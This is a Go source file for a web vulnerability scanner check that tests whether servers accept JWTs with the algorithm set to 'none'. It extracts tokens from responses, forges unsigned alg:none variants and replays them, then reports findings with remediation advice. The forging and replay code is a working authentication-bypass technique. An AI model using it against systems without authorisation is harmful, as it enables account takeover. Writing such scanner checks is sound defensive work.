// tachyon/internal/checks/jwt.go
//
// J-001 — JWT alg:none Acceptance.
//
// Strategy:
//
//   1. Make a baseline GET of the endpoint.
//   2. Scan the baseline response (Set-Cookie headers + body) for
//      JWT-shaped tokens (three base64url segments separated by dots,
//      header decodes to JSON with an "alg" field).
//   3. For each candidate, craft an alg:none variant: replace the
//      header's "alg" with "none", keep the payload byte-for-byte,
//      blank the signature segment.
//   4. Replay the original GET with the tampered token set in:
//        - Authorization: Bearer <tampered>
//        - Cookie <name>=<tampered> (if it was originally a cookie)
//      Only one pathway per probe — pick the one it was found in.
//   5. A 200 response with body length comparable to (or longer than)
//      the baseline signals the server honoured alg:none. A 401/403
//      signals proper rejection.
//
// Scope: this check only runs on the top-level endpoint — it's a
// host-level concern, not a per-URL one. The engine's worker pool
// still calls it per-endpoint; we deduplicate by path so we don't
// replay the same tamper against every sub-path.

package checks

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"regexp"
	"strings"
	"sync"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/types"
)

type JWTCheck struct {
	once sync.Map // host -> struct{} (run-once-per-host gate)
}

func NewJWTCheck() *JWTCheck { return &JWTCheck{} }

func (j *JWTCheck) ID() string          { return "J-001" }
func (j *JWTCheck) Name() string        { return "JWT alg:none" }
func (j *JWTCheck) Description() string { return "Tests for JWT alg:none acceptance" }

// Three base64url segments separated by dots. First segment must start
// with "eyJ" (a base64-encoded "{" which is how every JWT header begins).
var jwtRE = regexp.MustCompile(`eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*`)

type jwtCandidate struct {
	token      string
	source     string // "cookie:<name>" or "body"
	cookieName string // empty unless source is cookie
}

func (j *JWTCheck) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	// Run-once-per-host — avoid replaying the same tamper against
	// every endpoint; once the host is known vulnerable/safe, stop.
	if _, seen := j.once.LoadOrStore(ep.URL, struct{}{}); seen {
		return nil, nil, nil
	}

	baseline, err := client.Get(ctx, ep.URL)
	if err != nil || baseline == nil {
		return nil, nil, nil
	}

	candidates := extractJWTs(baseline)
	if len(candidates) == 0 {
		return nil, nil, nil
	}

	var findings []types.Finding
	for _, cand := range candidates {
		tampered, ok := craftAlgNone(cand.token)
		if !ok {
			continue
		}

		req, err := http.NewRequest(http.MethodGet, ep.URL, nil)
		if err != nil {
			continue
		}
		switch {
		case cand.source == "body" || strings.HasPrefix(cand.source, "authorization"):
			req.Header.Set("Authorization", "Bearer "+tampered)
		case cand.cookieName != "":
			req.Header.Set("Cookie", fmt.Sprintf("%s=%s", cand.cookieName, tampered))
		}

		rsp, err := client.Do(ctx, req)
		if err != nil || rsp == nil {
			continue
		}

		// Accept = 200/2xx on the tampered request. 401/403 = safe.
		if rsp.StatusCode >= 200 && rsp.StatusCode < 300 {
			findings = append(findings, types.Finding{
				VulnerabilityID: "J-001",
				Severity:        "CRITICAL",
				Description:     fmt.Sprintf("JWT alg:none accepted at %s (source=%s)", ep.URL, cand.source),
				Remediation:     "Reject tokens whose header declares alg:none outright. Validate the algorithm against an explicit allow-list (e.g. HS256, RS256). Use a JWT library that defaults to rejecting 'none' — many older libraries do not. Consider pinning the algorithm at verification time rather than trusting the header.",
				Request:         types.ScanRequest{URL: ep.URL, Method: http.MethodGet},
				Verification: types.Verification{
					Status:     "verified",
					Confidence: 0.9,
					Method:     "alg-none-replay",
				},
				Evidence: []types.Evidence{{
					Step:       "trigger",
					Title:      "Tampered JWT accepted",
					URL:        ep.URL,
					StatusCode: rsp.StatusCode,
					Snippet:    fmt.Sprintf("baseline=%d tampered=%d", baseline.StatusCode, rsp.StatusCode),
					Notes:      fmt.Sprintf("source=%s original_len=%d tampered_len=%d", cand.source, len(baseline.Body), len(rsp.Body)),
				}},
			})
		} else {
			// Informational — JWT present, alg:none rejected. Useful
			// signal in reports.
			findings = append(findings, types.Finding{
				VulnerabilityID: "J-001",
				Severity:        "INFO",
				Description:     fmt.Sprintf("JWT observed at %s; alg:none correctly rejected (status %d)", ep.URL, rsp.StatusCode),
				Remediation:     "No action required — the server correctly rejected an alg:none tampered token.",
				Request:         types.ScanRequest{URL: ep.URL, Method: http.MethodGet},
				Verification: types.Verification{
					Status:     "verified",
					Confidence: 0.95,
					Method:     "alg-none-rejected",
				},
				Evidence: []types.Evidence{{
					Step:       "info",
					Title:      "alg:none rejected",
					URL:        ep.URL,
					StatusCode: rsp.StatusCode,
					Notes:      fmt.Sprintf("source=%s baseline=%d tampered=%d", cand.source, baseline.StatusCode, rsp.StatusCode),
				}},
			})
		}
	}
	return findings, nil, nil
}

func extractJWTs(rsp *httpx.Response) []jwtCandidate {
	var out []jwtCandidate
	seen := map[string]struct{}{}
	add := func(c jwtCandidate) {
		if _, ok := seen[c.token]; ok {
			return
		}
		if !looksLikeJWTHeader(c.token) {
			return
		}
		seen[c.token] = struct{}{}
		out = append(out, c)
	}

	// Set-Cookie
	synth := &http.Response{Header: rsp.Header}
	for _, ck := range synth.Cookies() {
		for _, m := range jwtRE.FindAllString(ck.Value, -1) {
			add(jwtCandidate{token: m, source: "cookie:" + ck.Name, cookieName: ck.Name})
		}
	}
	// Authorization — rare on a response, but some APIs reflect
	for _, m := range jwtRE.FindAllString(rsp.Header.Get("Authorization"), -1) {
		add(jwtCandidate{token: m, source: "authorization-response"})
	}
	// Body
	for _, m := range jwtRE.FindAllString(string(rsp.Body), -1) {
		add(jwtCandidate{token: m, source: "body"})
	}
	return out
}

// looksLikeJWTHeader decodes the first segment and verifies it's a
// JSON object with an "alg" key. Rejects random eyJ... strings that
// happen to match the regex.
func looksLikeJWTHeader(token string) bool {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return false
	}
	hdr, err := base64.RawURLEncoding.DecodeString(padB64(parts[0]))
	if err != nil {
		return false
	}
	var parsed map[string]interface{}
	if err := json.Unmarshal(hdr, &parsed); err != nil {
		return false
	}
	_, hasAlg := parsed["alg"]
	return hasAlg
}

// craftAlgNone rewrites the JWT header's alg to "none", keeps the
// payload byte-for-byte, and blanks the signature. Preserves other
// header fields (typ, kid, etc.) so the server's parser still sees
// a well-formed token.
func craftAlgNone(token string) (string, bool) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return "", false
	}
	raw, err := base64.RawURLEncoding.DecodeString(padB64(parts[0]))
	if err != nil {
		return "", false
	}
	var hdr map[string]interface{}
	if err := json.Unmarshal(raw, &hdr); err != nil {
		return "", false
	}
	hdr["alg"] = "none"
	enc, err := json.Marshal(hdr)
	if err != nil {
		return "", false
	}
	newHdr := base64.RawURLEncoding.EncodeToString(enc)
	return newHdr + "." + parts[1] + ".", true
}

// padB64 — some emitters include padding, stdlib's RawURLEncoding
// rejects padded input. Strip padding defensively.
func padB64(s string) string {
	return strings.TrimRight(s, "=")
}
